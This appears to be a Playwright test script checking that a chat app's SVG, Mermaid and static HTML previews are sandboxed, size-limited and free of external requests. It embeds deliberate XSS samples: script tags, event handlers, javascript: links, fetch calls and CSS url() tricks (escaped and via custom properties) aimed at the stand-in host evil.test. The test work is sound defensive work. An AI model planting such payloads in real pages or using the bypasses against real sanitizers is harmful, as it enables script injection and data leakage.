// The chat page's SVG, Mermaid and static HTML previews in a real browser (Edge, same engine as WebView2), under the app's real CSP.
//   node tools/proof-chat-preview.mjs <output directory> [browser channel, default msedge]
// How the page is served, and what fails the run by itself: ui-in-edge.mjs. The conversations themselves: proof-chats.mjs.
import assert from 'node:assert/strict';
import { mkdirSync } from 'node:fs';
import { resolve } from 'node:path';
import { openUi } from './ui-in-edge.mjs';

const out = resolve(process.argv[2] || 'tmp/chat-preview');
mkdirSync(out, { recursive: true });

const SVG = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 260 80" width="260" height="80">
  <rect x="4" y="4" width="252" height="72" rx="12" fill="#EDEEEE"/>
  <circle cx="46" cy="40" r="20" fill="#161718"/>
  <path d="M38 40 l6 6 l12 -14" stroke="#fff" stroke-width="3" fill="none"/>
  <text x="86" y="44" font-size="15" fill="#161718">SVG 预览测试</text>
</svg>`;
const FLOW = `flowchart TD
  A[开始] --> B{能吃吗}
  B -->|能| C[吃]
  B -->|不能| D[不吃]`;
const SEQUENCE = `sequenceDiagram
  participant 用户
  participant 服务器
  用户->>服务器: 请求数据
  服务器-->>用户: 返回结果
  Note over 用户,服务器: 加密传输`;
const LONG_FLOW = `flowchart LR
  A[备份照片] --> B{电量 ≥ 50%?}
  B -->|是| C[拷贝固件到卡根目录]
  B -->|否| D[先充电]
  D --> B
  C --> E[按住 DISP/BACK 开机升级]
  E --> F[完成后格式化卡]`;
const fenced = (lang, code) => '```' + lang + '\n' + code + '\n```';
const DOT_PNG = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=';
const SVG_ICON = 'data:image/svg+xml,%3Csvg%20xmlns%3D%22http%3A%2F%2Fwww.w3.org%2F2000%2Fsvg%22%20width%3D%2220%22%20height%3D%2220%22%3E%3Crect%20width%3D%2220%22%20height%3D%2220%22%20rx%3D%224%22%20fill%3D%22%231d6b3a%22%2F%3E%3Cpath%20d%3D%22M5%2010l3%203%207-7%22%20stroke%3D%22%23fff%22%20stroke-width%3D%222%22%20fill%3D%22none%22%2F%3E%3C%2Fsvg%3E';

// Edge runs a sandboxed srcdoc frame out of process; with site isolation on, Playwright's page.route does not see the
// frame's own script request and the intercepted test server cannot serve it. Turning site isolation trials off for
// this proof keeps the real CSP and sandbox checks (opaque origin, parent DOM and Tauri objects still blocked).
const u = await openUi({ channel: process.argv[3] || 'msedge', args: ['--disable-site-isolation-trials'] });
const { browser, page, lang, theme, frame } = u;
const requests = [];
page.on('request', (r) => requests.push(r.url()));
const offsite = () => requests.filter((url) => !url.startsWith('https://plinth.test/') && !url.startsWith('data:') && !url.startsWith('about:'));
const mermaidRequests = () => requests.filter((url) => /\/third-party\/mermaid\/mermaid\.min\.js(\?|$)/.test(url)).length;
const runtimeRequests = () => requests.filter((url) => /\/js\/screens\/chat\/preview-runtime\.js\?channel=[a-f0-9]{32}$/.test(url)).length;
const childFrame = async () => {
  for (let i = 0; i < 200; i++) {
    const f = page.frames().find((fr) => fr !== page.mainFrame());
    if (f) return f;
    await page.waitForTimeout(50);
  }
  throw new Error('no preview frame');
};
try {
  const messages = (list) => page.evaluate(async (list) => {
    const { S } = window.__plinth, { blank } = await import('/js/screens/chat/chats.js');
    S.chat = { ...blank(), messages: list.map((m, i) => ({ id: i + 1, ...m })) };
    (await import('/js/store.js')).notify('chat');
  }, list);
  const one = (content, more = {}) => messages([{ role: 'assistant', model: 'Qwen3.5-9B', content, done: true, ...more }]);
  const previewButton = () => page.locator('[data-action="chat-preview"]');
  const previewPanel = () => page.locator('.md-preview');
  const imageReady = () => page.waitForFunction(() => {
    const img = document.querySelector('.md-preview img.md-preview-img');
    return !!img && img.complete && img.naturalWidth > 0 && img.naturalHeight > 0;
  });
  const errorText = () => page.locator('.md-preview .md-preview-error').innerText();

  /* ---------- only svg, mermaid and html, only when the reply is finished ---------- */
  await messages([
    { role: 'assistant', model: 'm', content: `${fenced('js', 'const a = 1;')}\n\n${fenced('svg', SVG)}\n\n${fenced('mermaid', FLOW)}\n\n${fenced('html', '<p>hi</p>')}`, done: true },
  ]);
  await frame();
  assert.equal(await previewButton().count(), 3, 'svg, mermaid and html blocks have a preview button, js does not');
  assert.equal(await page.locator('[data-action="chat-copy-code"]').count(), 4, 'every block keeps its copy button');
  assert.equal(await previewButton().nth(0).getAttribute('aria-expanded'), 'false');
  assert.equal(await previewPanel().count(), 0, 'nothing is expanded before a click');

  // A streaming reply has no preview button; it appears when the reply ends.
  await page.evaluate(() => document.querySelector('[data-action="chats-new"]').click());
  await page.evaluate(async () => {
    const { S } = window.__plinth, { blank } = await import('/js/screens/chat/chats.js');
    S.chat = { ...blank(), busy: true, messages: [
      { id: 1, role: 'user', content: 'draw', done: true },
      { id: 2, role: 'assistant', model: 'm', content: '```mermaid\n' + 'flowchart TD\n  A[开始] --> B[结束]', done: false },
    ] };
    (await import('/js/store.js')).notify('chat');
  });
  await frame();
  assert.equal(await previewButton().count(), 0, 'no preview button while streaming');
  await page.evaluate(() => {
    const { S } = window.__plinth;
    const m = S.chat.messages[1];
    m.content = '```mermaid\nflowchart TD\n  A[开始] --> B[结束]\n```';
    m.done = true; S.chat.busy = false;
    import('/js/store.js').then((s) => s.notify('chat'));
  });
  await page.waitForSelector('[data-action="chat-preview"]');
  assert.equal(await previewButton().count(), 1, 'the button appears once the reply is finished');

  /* ---------- lazy loading and the preview toggle (SVG) ---------- */
  assert.equal(mermaidRequests(), 0, 'Mermaid is not loaded before a mermaid preview is opened');
  await one(fenced('svg', SVG));
  await frame();
  await previewButton().click();
  await imageReady();
  assert.equal(await previewButton().getAttribute('aria-expanded'), 'true');
  assert.match(await previewButton().innerText(), /Hide preview/);
  const svgImage = await page.evaluate(() => {
    const img = document.querySelector('.md-preview img.md-preview-img');
    return { src: img.src.startsWith('data:image/svg+xml;base64,'), alt: img.alt, w: img.naturalWidth, h: img.naturalHeight };
  });
  assert.deepEqual(svgImage, { src: true, alt: 'SVG preview', w: 260, h: 80 });
  assert.match(await page.locator('.md-preview').innerText(), /scripts do not run/);
  await previewButton().click();
  assert.equal(await previewPanel().count(), 0, 'a second click puts the preview away');
  assert.equal(await previewButton().getAttribute('aria-expanded'), 'false');
  assert.match(await previewButton().innerText(), /Preview/);

  /* ---------- the pinned Mermaid file loads on demand and draws in the page ---------- */
  await one(fenced('mermaid', FLOW));
  await frame();
  await previewButton().click();
  await page.waitForSelector('.md-preview[data-kind="mermaid"] img.md-preview-img');
  await imageReady();
  assert.equal(mermaidRequests(), 1, 'the Mermaid file is loaded once, from the app itself');
  assert.equal(await page.evaluate(() => document.querySelectorAll('.md-preview script, .md-preview iframe, .md-preview foreignObject').length), 0);
  const flowImage = await page.evaluate(() => {
    const img = document.querySelector('.md-preview img.md-preview-img');
    return { src: img.src.startsWith('data:image/svg+xml;base64,'), alt: img.alt, w: img.naturalWidth, h: img.naturalHeight };
  });
  assert.equal(flowImage.src, true);
  assert.equal(flowImage.alt, 'Diagram preview');
  assert.ok(flowImage.w > 100 && flowImage.h > 100, `flow chart has a real size: ${JSON.stringify(flowImage)}`);
  assert.match(await page.locator('.md-preview').innerText(), /scripts do not run/);
  // the Mermaid library does not leave its own nodes in the page
  assert.equal(await page.evaluate(() => document.querySelectorAll('body > svg, body > div[id^="dplinth"]').length), 0);

  /* ---------- malicious SVG: no script or event runs, no external request is made ---------- */
  const evilSvg = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 200 100" onload="window.svgHit=1">
    <script>window.svgHit=2; fetch('https://evil.test/script.js')</script>
    <rect width="200" height="100" fill="#EDEEEE" onload="window.svgHit=3" onerror="window.svgHit=4"/>
    <image href="https://evil.test/pic.png" width="10" height="10" onerror="window.svgHit=5"/>
    <a href="javascript:window.svgHit=6"><text x="10" y="30">x</text></a>
    <foreignObject><body xmlns="http://www.w3.org/1999/xhtml"><img src="https://evil.test/fo.png" onerror="window.svgHit=7"/></body></foreignObject>
    <style>@import url(https://evil.test/style.css); rect { fill: url(https://evil.test/fill.svg#x); }</style>
  </svg>`;
  await one(fenced('svg', evilSvg));
  await frame();
  const beforeEvil = requests.length;
  await previewButton().click();
  await imageReady();
  await page.waitForTimeout(400);
  assert.equal(await page.evaluate(() => window.svgHit), undefined, 'SVG scripts and event attributes did not run');
  assert.deepEqual(requests.slice(beforeEvil).filter((url) => !url.startsWith('data:')), [], 'the SVG made no network request');
  assert.equal(await page.evaluate(() => document.querySelectorAll('.md-preview script, .md-preview img[src^="http"]').length), 0);
  await previewButton().click();

  /* ---------- malicious Mermaid labels stay static text ---------- */
  const evilMermaid = `flowchart TD
  A["<script>window.mmHit=1</script>"] --> B[<img src=x onerror="window.mmHit=2">]
  click A "https://evil.test/click"`;
  await one(fenced('mermaid', evilMermaid));
  await frame();
  const beforeEvilMm = requests.length;
  await previewButton().click();
  await imageReady();
  await page.waitForTimeout(400);
  assert.equal(await page.evaluate(() => window.mmHit), undefined, 'Mermaid labels did not run');
  assert.deepEqual(requests.slice(beforeEvilMm).filter((url) => !url.startsWith('data:')), [], 'the diagram made no network request');
  await previewButton().click();

  /* ---------- static HTML: sandboxed srcdoc frame, whitelist DOM, CSSOM, no scripts, no remote loads ---------- */
  const evilHtml = `<!doctype html>
<html lang="zh-CN" class="root-page" style="background-color: rgb(250, 250, 250); background-image: url(https://evil.test/htmlbg.png)" onclick="window.top.__htmlHit='html'"><head><meta charset="utf-8">
<meta http-equiv="refresh" content="0;url=https://evil.test/nav">
<link rel="stylesheet" href="https://evil.test/site.css">
<style>
  @import url(https://evil.test/import.css);
  @font-face { font-family: EvilFont; src: url(https://evil.test/evil.woff2); }
  .evil { background-image: url(https://evil.test/bg.png); color: rgb(200, 10, 10); }
  .escape { background-image: \\75 rl(https://evil.test/esc.png); color: rgb(11, 22, 33); }
  .custom { --u: url(https://evil.test/custom.png); background-image: var(--u); }
  .safe { color: rgb(1, 2, 3); }
  .icon { background-image: url(${SVG_ICON}); }
  .w-1\\/2 { width: 50%; }
  .sm\\:flex { display: flex; }
  .quote::before { content: "\\A"; color: rgb(7, 8, 9); }
  .page #escaped { color: rgb(5, 6, 7); }
  .root-page #escaped { padding-left: 11px; }
</style>
<script>window.top.__htmlHit = 'script'; fetch('https://evil.test/fetch')</script>
</head><body class="page" style="color: rgb(10, 20, 30); background-color: rgb(240, 240, 240); background-image: url(https://evil.test/bodybg.png)" onload="window.top.__htmlHit='body'">
  <h1>静态预览</h1>
  <p class="safe">safe text</p>
  <p class="evil">evil text</p>
  <p class="escape">escape text</p>
  <p class="custom">custom text</p>
  <p id="escaped" class="w-1/2 sm:flex quote" style="--marker: '\\A'; border-top: 3px solid rgb(4, 5, 6)" onclick="window.top.__htmlHit='escaped'">escaped text</p>
  <p id="inline" style="color: rgb(9, 8, 7); background-image: url(https://evil.test/inline.png); border-left: 2px solid; border-image-source: \\75 rl(https://evil.test/inline-esc.png)" onclick="window.top.__htmlHit='click'">inline text</p>
  <span class="icon">icon</span>
  <img src="https://evil.test/remote.png" onerror="window.top.__htmlHit='remote'" alt="remote alt">
  <img src="${DOT_PNG}" alt="dot" onerror="window.top.__htmlHit='dot'">
  <img src="data:image/png;base64,@@@bad" alt="bad" onerror="window.top.__htmlHit='bad'">
  <iframe src="https://evil.test/frame"></iframe>
  <object data="https://evil.test/obj"></object>
  <embed src="https://evil.test/embed">
  <svg onload="window.top.__htmlHit='svg'"><foreignObject><img src="https://evil.test/fo.png" onerror="window.top.__htmlHit='fo'"></foreignObject></svg>
  <a href="https://evil.test/link" target="_top">a link</a>
  <form action="https://evil.test/form"><input name="x"><button>submit</button></form>
  <table><thead><tr><th>名</th><th>值</th></tr></thead><tbody><tr><td rowspan="1">一</td><td>二</td></tr></tbody></table>
  <ul><li>项</li></ul>
  <pre><code>code</code></pre>
  <blockquote>quote</blockquote>
  <strong>bold</strong><em>em</em><br><hr>
</body></html>`;
  await one(fenced('html', evilHtml));
  await frame();
  const beforeHtml = requests.length;
  const runtimeBefore = runtimeRequests();
  const urlBefore = page.url();
  await previewButton().click();
  await page.waitForSelector('.md-preview iframe.md-preview-frame');
  const iframeAttrs = await page.evaluate(() => {
    const f = document.querySelector('.md-preview iframe.md-preview-frame');
    return {
      sandbox: f.getAttribute('sandbox'),
      referrer: f.getAttribute('referrerpolicy'),
      title: f.getAttribute('title'),
      srcdoc: f.getAttribute('srcdoc'),
      src: f.getAttribute('src'),
      kind: document.querySelector('.md-preview')?.dataset.kind,
      note: document.querySelector('.md-preview .md-preview-note')?.textContent,
    };
  });
  assert.equal(iframeAttrs.sandbox, 'allow-scripts', 'the frame only gets allow-scripts, never allow-same-origin');
  assert.equal(iframeAttrs.sandbox.includes('allow-same-origin'), false);
  assert.equal(iframeAttrs.referrer, 'no-referrer');
  assert.equal(iframeAttrs.title, 'HTML preview');
  assert.equal(iframeAttrs.src, null, 'the frame has no src; only the fixed srcdoc shell');
  assert.match(iframeAttrs.srcdoc, /^<!doctype html>/);
  assert.match(iframeAttrs.srcdoc, /src="\/js\/screens\/chat\/preview-runtime\.js\?channel=[a-f0-9]{32}"/);
  assert.doesNotMatch(iframeAttrs.srcdoc, /evil\.test|onerror|window\.top|静态预览/);
  assert.equal(iframeAttrs.kind, 'html');
  assert.match(iframeAttrs.note, /Static preview: scripts do not run and remote images and resources do not load/);
  const htmlFrame = await childFrame();
  await htmlFrame.waitForSelector('h1', { timeout: 5000 });
  await page.waitForTimeout(400);
  const frameInfo = await htmlFrame.evaluate(() => {
    const all = [...document.body.querySelectorAll('*')];
    const attrs = all.flatMap((el) => [...el.attributes].map((a) => a.name));
    const styleOf = (sel, prop) => { const el = document.querySelector(sel); return el ? getComputedStyle(el).getPropertyValue(prop) : null; };
    let parentDoc = 'open';
    try { parentDoc = !!parent.document; } catch (e) { parentDoc = 'blocked:' + e.name; }
    let storage = 'open';
    try { void localStorage.length; } catch (e) { storage = 'blocked:' + e.name; }
    let parentTauri = 'open';
    try { parentTauri = typeof parent.__TAURI__; } catch (e) { parentTauri = 'blocked:' + e.name; }
    let topHit = 'blocked';
    try { topHit = String(window.top.__htmlHit); } catch { topHit = 'blocked'; }
    return {
      origin: window.origin,
      href: location.href,
      parentDoc,
      storage,
      parentTauri,
      topHit,
      internals: typeof window.__TAURI_INTERNALS__,
      tags: all.map((el) => el.localName),
      attrs,
      text: document.body.textContent,
      images: [...document.images].map((img) => ({ src: String(img.getAttribute('src') || '').slice(0, 32), alt: img.alt, w: img.naturalWidth })),
      safeColor: styleOf('.safe', 'color'),
      evilColor: styleOf('.evil', 'color'),
      evilBg: styleOf('.evil', 'background-image'),
      escapeColor: styleOf('.escape', 'color'),
      escapeBg: styleOf('.escape', 'background-image'),
      customBg: styleOf('.custom', 'background-image'),
      inlineColor: styleOf('#inline', 'color'),
      inlineBg: styleOf('#inline', 'background-image'),
      inlineBorderImage: styleOf('#inline', 'border-image-source'),
      inlineBorderLeft: styleOf('#inline', 'border-left-width'),
      iconBg: styleOf('.icon', 'background-image'),
      bodyClass: document.body.className,
      bodyColor: styleOf('body', 'color'),
      bodyBg: styleOf('body', 'background-color'),
      bodyBgImage: styleOf('body', 'background-image'),
      bodyOnAttrs: [...document.body.attributes].map((a) => a.name).filter((n) => n.startsWith('on')),
      htmlLang: document.documentElement.getAttribute('lang'),
      htmlClass: document.documentElement.className,
      htmlBg: styleOf('html', 'background-color'),
      htmlBgImage: styleOf('html', 'background-image'),
      htmlOnAttrs: [...document.documentElement.attributes].map((a) => a.name).filter((n) => n.startsWith('on')),
      escapedDisplay: styleOf('.sm\\:flex', 'display'),
      escapedWidth: styleOf('.w-1\\/2', 'width'),
      escapedPadding: styleOf('#escaped', 'padding-left'),
      escapedColor: styleOf('#escaped', 'color'),
      escapedBeforeContent: (() => { const el = document.querySelector('#escaped'); return el ? getComputedStyle(el, '::before').content : null; })(),
      escapedBeforeColor: (() => { const el = document.querySelector('#escaped'); return el ? getComputedStyle(el, '::before').color : null; })(),
      escapedBorder: styleOf('#escaped', 'border-top-width'),
      escapedBorderColor: styleOf('#escaped', 'border-top-color'),
      escapedMarker: (() => { const el = document.querySelector('#escaped'); return el ? el.style.getPropertyValue('--marker') : null; })(),
      bodyWidth: document.body.clientWidth,
      sheets: document.adoptedStyleSheets.map((s) => [...s.cssRules].map((r) => r.cssText)),
      scripts: document.querySelectorAll('script').length,
      hit: window.__htmlHit,
    };
  });
  const forbidden = new Set(['script', 'style', 'link', 'meta', 'iframe', 'object', 'embed', 'form', 'input', 'button', 'svg', 'foreignobject', 'a', 'template', 'noscript', 'video', 'audio', 'canvas']);
  assert.deepEqual(frameInfo.tags.filter((t) => forbidden.has(t)), [], 'no active or form elements in the built DOM');
  assert.equal(frameInfo.attrs.filter((n) => n.startsWith('on')).length, 0, 'no event handler attributes copied');
  assert.equal(frameInfo.scripts, 0, 'no script element in the rendered frame');
  assert.equal(frameInfo.origin, 'null', 'the sandboxed frame has an opaque origin');
  assert.equal(frameInfo.href, 'about:srcdoc');
  assert.match(frameInfo.parentDoc, /^blocked:/, 'the frame cannot read the parent document');
  assert.match(frameInfo.storage, /^blocked:/, 'the frame cannot use the app origin storage');
  assert.match(frameInfo.parentTauri, /^blocked:/, 'the frame cannot reach the parent Tauri objects');
  assert.equal(frameInfo.internals, 'undefined', 'no Tauri internals in this Edge context');
  assert.equal(frameInfo.topHit, 'blocked');
  assert.equal(frameInfo.hit, undefined);
  assert.equal(await page.evaluate(() => window.__htmlHit), undefined, 'model scripts and event handlers did not run');
  assert.match(frameInfo.text, /静态预览/);
  assert.match(frameInfo.text, /safe text/);
  assert.match(frameInfo.text, /evil text/);
  assert.match(frameInfo.text, /remote alt/, 'remote images become their alt text');
  assert.match(frameInfo.text, /a link/, 'link text stays, without an anchor');
  assert.doesNotMatch(frameInfo.text, /submit/, 'button and form controls are dropped');
  assert.ok(frameInfo.images.length >= 1, 'embedded data image is kept');
  assert.ok(frameInfo.images.every((i) => i.src.startsWith('data:image/')), 'only data: image sources are created');
  assert.ok(frameInfo.images.some((i) => i.w > 0), 'the embedded data image loads');
  assert.equal(frameInfo.safeColor, 'rgb(1, 2, 3)', 'style element applied through CSSOM despite @import');
  assert.equal(frameInfo.evilColor, 'rgb(200, 10, 10)', 'safe declarations of a rule with an external url still apply');
  assert.equal(frameInfo.evilBg, 'none', 'external url() in a style element is removed');
  assert.equal(frameInfo.escapeColor, 'rgb(11, 22, 33)', 'a rule with an escaped url() keeps its safe declarations');
  assert.equal(frameInfo.escapeBg, 'none', 'escaped url() is removed too');
  assert.equal(frameInfo.customBg, 'none', 'url() hidden in a custom property is removed');
  assert.equal(frameInfo.bodyClass, 'page', 'safe class on <body> is copied');
  assert.equal(frameInfo.bodyColor, 'rgb(10, 20, 30)', 'safe inline style on <body> is applied');
  assert.equal(frameInfo.bodyBg, 'rgb(240, 240, 240)', 'safe background colour on <body> is applied');
  assert.equal(frameInfo.bodyBgImage, 'none', 'external url() on <body> is removed');
  assert.deepEqual(frameInfo.bodyOnAttrs, [], 'event attributes on <body> are dropped');
  assert.equal(frameInfo.htmlLang, 'zh-CN', 'safe lang on <html> is copied');
  assert.equal(frameInfo.htmlClass, 'root-page', 'safe class on <html> is copied');
  assert.equal(frameInfo.htmlBg, 'rgb(250, 250, 250)', 'safe inline style on <html> is applied');
  assert.equal(frameInfo.htmlBgImage, 'none', 'external url() on <html> is removed');
  assert.deepEqual(frameInfo.htmlOnAttrs, [], 'event attributes on <html> are dropped');
  assert.equal(frameInfo.escapedPadding, '11px', 'stylesheet rule reached through the html class applies');
  assert.equal(frameInfo.escapedColor, 'rgb(5, 6, 7)', 'stylesheet rule reached through the body class applies');
  assert.equal(frameInfo.escapedDisplay, 'flex', 'escaped class selector .sm\\:flex still matches');
  assert.ok(Math.abs(parseFloat(frameInfo.escapedWidth) - frameInfo.bodyWidth / 2) <= 1, `escaped class selector .w-1\\/2 still matches: ${frameInfo.escapedWidth} of ${frameInfo.bodyWidth}`);
  assert.match(frameInfo.escapedBeforeContent, /\\a/i, 'escaped string content "\\A" keeps its escape instead of becoming a raw newline');
  assert.equal(frameInfo.escapedBeforeColor, 'rgb(7, 8, 9)', 'the rule with an escaped string keeps its other declarations');
  assert.equal(frameInfo.escapedBorder, '3px', 'inline style with an escaped string keeps its other declarations');
  assert.equal(frameInfo.escapedBorderColor, 'rgb(4, 5, 6)', 'inline style colour with an escaped value survives');
  assert.match(frameInfo.escapedMarker, /\\a/i, 'inline custom property keeps its CSS escape');
  assert.ok(frameInfo.sheets.some((rules) => rules.some((t) => t.includes('.sm\\:flex'))), 'the stylesheet was parsed from the original escaped CSS');
  assert.ok(frameInfo.sheets.some((rules) => rules.some((t) => t.includes('.w-1\\/2'))), 'escaped selector survives in the parsed stylesheet');
  assert.equal(frameInfo.inlineColor, 'rgb(9, 8, 7)', 'style attribute applied through CSSOM');
  assert.equal(frameInfo.inlineBg, 'none', 'external url() in a style attribute is removed');
  assert.equal(frameInfo.inlineBorderImage, 'none', 'escaped url() in a style attribute is removed too');
  assert.equal(frameInfo.inlineBorderLeft, '2px', 'the safe declaration next to the escaped inline url still applies');
  assert.match(frameInfo.iconBg, /data:image\/svg\+xml/, 'data: image in CSS url() is kept');
  assert.deepEqual(offsite(), [], 'no external request was made by the HTML preview');
  assert.deepEqual(requests.slice(beforeHtml).filter((url) => !url.startsWith('data:') && !url.startsWith('about:') && !/\/js\/screens\/chat\/preview-runtime\.js\?channel=[a-f0-9]{32}$/.test(url)), [], 'the preview only loaded the app runtime script');
  assert.equal(runtimeRequests(), runtimeBefore + 1, 'the trusted runtime is loaded once from the app itself');
  assert.equal(page.url(), urlBefore, 'the page did not navigate');
  await htmlFrame.locator('p.safe').click();
  await page.waitForTimeout(150);
  assert.equal(page.url(), urlBefore, 'clicking rendered text does not navigate');

  // Closing removes the frame; opening again uses a fresh random channel.
  await previewButton().click();
  assert.equal(await previewPanel().count(), 0, 'a second click puts the html preview away');
  await previewButton().click();
  await page.waitForSelector('.md-preview iframe.md-preview-frame');
  const secondSrc = await page.evaluate(() => document.querySelector('.md-preview iframe')?.getAttribute('srcdoc') || '');
  const firstChannel = /channel=([a-f0-9]{32})/.exec(iframeAttrs.srcdoc)?.[1];
  const secondChannel = /channel=([a-f0-9]{32})/.exec(secondSrc)?.[1];
  assert.ok(firstChannel && secondChannel && firstChannel !== secondChannel, 'each preview uses a fresh channel');
  const htmlFrame2 = await childFrame();
  await htmlFrame2.waitForSelector('h1', { timeout: 5000 });
  await previewButton().click();
  assert.equal(await previewPanel().count(), 0);

  // Oversized source is refused before a frame is made; source and copy stay.
  const tooBigHtml = '<!doctype html><div>' + '<p>很长的段落</p>'.repeat(30000) + '</div>';
  assert.ok(tooBigHtml.length > 200_000);
  await one(fenced('html', tooBigHtml));
  await frame();
  const tHtmlBig = Date.now();
  await previewButton().click();
  await page.waitForSelector('.md-preview .md-preview-error');
  assert.match(await errorText(), /Too large to preview/);
  assert.ok(Date.now() - tHtmlBig < 3000, 'oversized HTML is refused quickly');
  assert.equal(await page.locator('.md-preview iframe').count(), 0, 'no frame is made for an oversized page');
  assert.equal(await page.locator('.md-code pre code').innerText(), tooBigHtml, 'the huge source stays');
  await page.evaluate(() => { window.copied.length = 0; });
  await page.locator('[data-action="chat-copy-code"]').click();
  assert.deepEqual(await page.evaluate(() => window.copied), [tooBigHtml], 'copy still copies the huge source');
  await previewButton().click();

  // A page under the source limit but over the frame's element budget is refused by the runtime.
  const manyNodes = '<!doctype html>' + '<b>x</b>'.repeat(21000);
  assert.ok(manyNodes.length < 200_000);
  await one(fenced('html', manyNodes));
  await frame();
  const tMany = Date.now();
  await previewButton().click();
  await page.waitForSelector('.md-preview .md-preview-error');
  assert.match(await errorText(), /Too large to preview/);
  assert.ok(Date.now() - tMany < 5000, 'the element budget stops a huge DOM in bounded time');
  assert.equal(await page.locator('.md-preview iframe').count(), 0);
  assert.equal(await page.locator('.md-code pre code').innerText(), manyNodes);
  await previewButton().click();

  /* ---------- bad syntax: short reason, source and copy button stay ---------- */
  await lang('en');
  await one(fenced('mermaid', 'flowchart TD\n  A[开始 --> B'));
  await frame();
  await previewButton().click();
  await page.waitForSelector('.md-preview .md-preview-error');
  const mmError = await errorText();
  assert.match(mmError, /Diagram syntax error: can't preview/);
  assert.match(mmError, /Unclosed node label|line 2/i);
  assert.equal(await page.locator('.md-code pre code').innerText(), 'flowchart TD\n  A[开始 --> B', 'the source stays');
  await page.evaluate(() => { window.copied.length = 0; });
  await page.locator('[data-action="chat-copy-code"]').click();
  assert.deepEqual(await page.evaluate(() => window.copied), ['flowchart TD\n  A[开始 --> B'], 'copy still copies the source');
  await previewButton().click();

  await one(fenced('svg', '<svg><rect></svg>'));
  await frame();
  await previewButton().click();
  await page.waitForSelector('.md-preview .md-preview-error');
  const svgError = await errorText();
  assert.match(svgError, /SVG syntax error: can't preview/);
  assert.match(svgError, /Opening and ending tag mismatch|line 1/i);
  assert.match(await page.locator('.md-code pre code').innerText(), /<svg><rect><\/svg>/);
  assert.equal(await page.locator('[data-action="chat-copy-code"]').count(), 1);
  await previewButton().click();

  /* ---------- very large diagrams: a big one draws, oversized ones say why quickly ---------- */
  const tooBigMermaid = 'flowchart TD\n' + '  A[很长的节点内容] --> B[另一个节点]\n'.repeat(2500);
  assert.ok(tooBigMermaid.length > 50_000);
  await one(fenced('mermaid', tooBigMermaid));
  await frame();
  const beforeBig = mermaidRequests();
  const tBig = Date.now();
  await previewButton().click();
  await page.waitForSelector('.md-preview .md-preview-error');
  assert.match(await errorText(), /Too large to preview/);
  assert.ok(Date.now() - tBig < 3000, 'oversized Mermaid is refused without rendering');
  assert.equal(mermaidRequests(), beforeBig, 'oversized Mermaid is refused before loading the file');
  assert.equal(await page.locator('.md-code pre code').innerText(), tooBigMermaid, 'the huge source stays');
  await previewButton().click();

  const tooBigSvg = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10">' + '<rect width="1" height="1"/>'.repeat(20_000) + '</svg>';
  assert.ok(tooBigSvg.length > 500_000);
  await one(fenced('svg', tooBigSvg));
  await frame();
  await previewButton().click();
  await page.waitForSelector('.md-preview .md-preview-error');
  assert.match(await errorText(), /Too large to preview/);
  assert.equal(await page.locator('.md-code pre code').innerText(), tooBigSvg);
  await previewButton().click();

  // A large but allowed diagram still draws, without freezing the page.
  const bigFlow = 'flowchart TD\n' + Array.from({ length: 300 }, (_, i) => `  N${i}[节点${i} 步骤处理]` + (i ? `\n  N${i - 1} --> N${i}` : '')).join('\n');
  await one(fenced('mermaid', bigFlow));
  await frame();
  const started = Date.now();
  await previewButton().click();
  await imageReady();
  const bigDim = await page.evaluate(() => { const i = document.querySelector('.md-preview img.md-preview-img'); return [i.naturalWidth, i.naturalHeight]; });
  assert.ok(bigDim[0] > 0 && bigDim[1] > 1000, `large diagram drew: ${JSON.stringify(bigDim)}`);
  assert.ok(Date.now() - started < 15_000, 'large diagram drew in bounded time');
  await previewButton().click();

  // Exceeding the 500-edge default limit shows the existing diagram error instead of drawing a huge graph.
  const tooManyEdges = 'flowchart TD\n' + Array.from({ length: 501 }, (_, i) => `  N${i} --> N${i + 1}`).join('\n');
  assert.ok(tooManyEdges.length < 50_000);
  await one(fenced('mermaid', tooManyEdges));
  await frame();
  await previewButton().click();
  await page.waitForSelector('.md-preview .md-preview-error');
  const edgeError = await errorText();
  assert.match(edgeError, /Diagram syntax error: can't preview/);
  assert.match(edgeError, /Edge limit exceeded/);
  assert.match(edgeError, /500/);
  assert.equal(await page.locator('.md-code pre code').innerText(), tooManyEdges);
  await previewButton().click();

  /* ---------- screenshots: Chinese nodes, flowchart, sequence, light and dark ---------- */
  await lang('zh-CN');
  await theme('light');
  await one(`流程图：\n\n${fenced('mermaid', LONG_FLOW)}`);
  await frame();
  await previewButton().click();
  await imageReady();
  await page.evaluate(() => document.querySelector('.reply-block').scrollIntoView({ block: 'start' }));
  await page.waitForTimeout(200);
  await page.screenshot({ path: resolve(out, 'chat-preview-flow-zh-light.png') });

  await one(`时序图：\n\n${fenced('mermaid', SEQUENCE)}`);
  await frame();
  await previewButton().click();
  await imageReady();
  await page.evaluate(() => document.querySelector('.reply-block').scrollIntoView({ block: 'start' }));
  await page.waitForTimeout(200);
  await page.screenshot({ path: resolve(out, 'chat-preview-sequence-zh-light.png') });

  await theme('dark');
  await one(`流程图（深色）：\n\n${fenced('mermaid', LONG_FLOW)}`);
  await frame();
  await previewButton().click();
  await imageReady();
  await page.evaluate(() => document.querySelector('.reply-block').scrollIntoView({ block: 'start' }));
  await page.waitForTimeout(200);
  await page.screenshot({ path: resolve(out, 'chat-preview-flow-zh-dark.png') });

  await theme('light');
  await one(`SVG：\n\n${fenced('svg', SVG)}`);
  await frame();
  await previewButton().click();
  await imageReady();
  await page.evaluate(() => document.querySelector('.reply-block').scrollIntoView({ block: 'start' }));
  await page.waitForTimeout(200);
  await page.screenshot({ path: resolve(out, 'chat-preview-svg-zh-light.png') });

  /* ---------- screenshots: static HTML preview, Chinese typography light and dark ---------- */
  const NICE_HTML = `<!doctype html>
<html lang="zh-CN"><head><meta charset="utf-8">
<style>
  body { margin: 0; padding: 18px 22px; font-family: "Microsoft YaHei UI", "Microsoft YaHei", "Noto Sans CJK SC", sans-serif; color: #1f2328; background: #fff; line-height: 1.65; }
  h1 { margin: 0 0 6px; font-size: 20px; font-weight: 700; color: #161718; }
  p { margin: 6px 0 12px; font-size: 14px; }
  .card { border: 1px solid #d9dce0; border-radius: 10px; padding: 12px 14px; background: #f7f8f9; }
  .row { display: flex; align-items: center; gap: 10px; margin: 8px 0; }
